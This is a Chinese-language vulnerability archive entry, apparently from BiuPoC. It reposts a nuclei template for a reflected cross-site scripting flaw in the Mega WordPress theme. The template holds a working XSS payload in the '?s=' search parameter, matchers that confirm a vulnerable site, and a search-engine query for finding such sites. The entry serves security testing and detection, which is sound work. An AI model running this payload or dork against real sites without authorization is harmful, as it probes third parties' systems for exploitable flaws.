---
title: 'wp-mega-theme: Mega Wordpress Theme - Cross site scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wp mega theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-mega-theme.yaml
biupoc_url: https://poc.biu.life/ti/r8pbH2qy9fwZ6xrW0G4SDYuHoJ6rbZ6rD2Z8xoKXujBXwduXYEW3nATkF_dw3DK2xv1XT1Z7o9P5rcF8QYRAykINugXlv_ilm2hyNks
references:
- https://s4e.io/tools/mega-wordpress-theme-cross-site-scripting
- https://www.scribd.com/document/750003702/nykaa
---

# wp-mega-theme: Mega Wordpress Theme - Cross site scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r8pbH2qy9fwZ6xrW0G4SDYuHoJ6rbZ6rD2Z8xoKXujBXwduXYEW3nATkF_dw3DK2xv1XT1Z7o9P5rcF8QYRAykINugXlv_ilm2hyNks) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wp mega theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress theme with a 'Mega-Theme' design is vulnerable to a reflected XSS attack through the '?s=' parameter.

## PoC

```yaml
id: wp-mega-theme

info:
  name: Mega Wordpress Theme - Cross site scripting
  author: r3Y3r53
  severity: medium
  description: |
    WordPress theme with a 'Mega-Theme' design is vulnerable to a reflected XSS attack through the '?s=' parameter.
  reference:
    - https://cxsecurity.com/issue/WLB-2021120027
    - https://www.zhaket.com/web/megawp-wordpress-theme
  metadata:
    verified: true
    max-request: 1
    google-query: Megawp-Theme
  tags: wp,wp-theme,wordpress,xss,mega,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?s=%22%3E%3Cscript%3Ealert(`document.domain`)%3C/script%3E"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "script&gt;alert(`document.domain`)&lt;/script") && contains(body, "mega-theme")'
        condition: and
# digest: 4a0a004730450221009f82093ded0caf30daf35af21d74bd22f9e34e8a3c3e32836d5ba768d4f891d1022043d773f62f2e58d1634bcfda87e670c0d431a7ecd8093fa80e5b29151074d228:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-mega-theme-mega-wordpress-theme-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-mega-theme-mega-wordpress-theme-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-mega-theme.yaml
- https://s4e.io/tools/mega-wordpress-theme-cross-site-scripting
- https://www.scribd.com/document/750003702/nykaa
